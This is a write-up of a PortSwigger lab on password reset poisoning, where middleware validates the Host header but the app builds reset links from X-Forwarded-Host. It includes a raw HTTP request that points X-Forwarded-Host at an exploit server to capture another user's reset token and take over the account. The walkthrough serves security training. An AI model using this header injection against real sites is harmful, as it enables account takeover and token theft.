# Lab: Password Reset Poisoning via Middleware

**Category:** Authentication (Other Mechanisms)
**Difficulty:** Practitioner
**Lab link:** https://portswigger.net/web-security/authentication/other-mechanisms/lab-password-reset-poisoning-via-middleware

## Overview

This lab combines classic **Host header password reset poisoning** with
a middleware component that validates the request's `Host` header against
an allow-list — but the application code that actually builds the
password reset email link trusts a *different*, secondary header
(`X-Forwarded-Host`) instead. Because the middleware never inspects that
secondary header, an attacker can keep the `Host` header legitimate (to
satisfy the middleware) while poisoning `X-Forwarded-Host` with an
attacker-controlled domain, causing the emailed reset link to point there
instead.

## Vulnerability Point Identified

- **Endpoint:** `POST /forgot-password`
- **Headers in play:** `Host` (checked by the middleware's allow-list)
  vs. `X-Forwarded-Host` (used by the application when constructing the
  absolute reset link embedded in the outgoing email).

## Analysis

1. Intercept a normal password reset request for your own account and
   send it to Burp Repeater.

2. Add an `X-Forwarded-Host` header pointing to the lab's exploit server,
   keeping the original `Host` header unchanged so the middleware's
   allow-list check still passes:
   
   POST /forgot-password HTTP/1.1
   Host: YOUR-LAB-ID.web-security-academy.net
   X-Forwarded-Host: YOUR-EXPLOIT-SERVER-ID.exploit-server.net
   Content-Type: application/x-www-form-urlencoded

   username=carlos

3. Send the request. The middleware allows it through (valid `Host`), but
   the application builds `carlos`'s password reset email using
   `X-Forwarded-Host` for the link's domain.

![alt text](screenshots/5.1.png)

4. Access the lab's exploit server access log (or email client, depending
   on lab configuration) to retrieve the reset link that was generated —
   it should now point at your exploit server domain with `carlos`'s
   valid reset token appended, e.g.:
   
![alt text](screenshots/5.2.png)

5. With `carlos`'s valid reset token recovered, submit a new password
   directly against the real application:

6. Log in as `carlos` using the new password.


## Result

The lab is solved once you successfully log in as `carlos` after resetting
their password via the middleware-poisoned reset link. PortSwigger marks
the lab as **Solved**.

![alt text](screenshots/5.3.png)

## Key Concepts

- **Host header poisoning, generalized:** The classic attack (poisoning
  the `Host` header itself to redirect password reset links) is extended
  here to any header the *application* trusts for URL generation — if a
  middleware's security check and the application's URL-building logic
  disagree about which header is authoritative, an attacker can satisfy
  one while poisoning the other.
- **Reverse-proxy headers are a common source of this mismatch:**
  `X-Forwarded-Host` and similar headers exist for legitimate
  load-balancer/proxy scenarios, but any component that blindly trusts
  them for security-sensitive decisions (without the whole chain agreeing
  on validation) reintroduces exactly this class of bug.
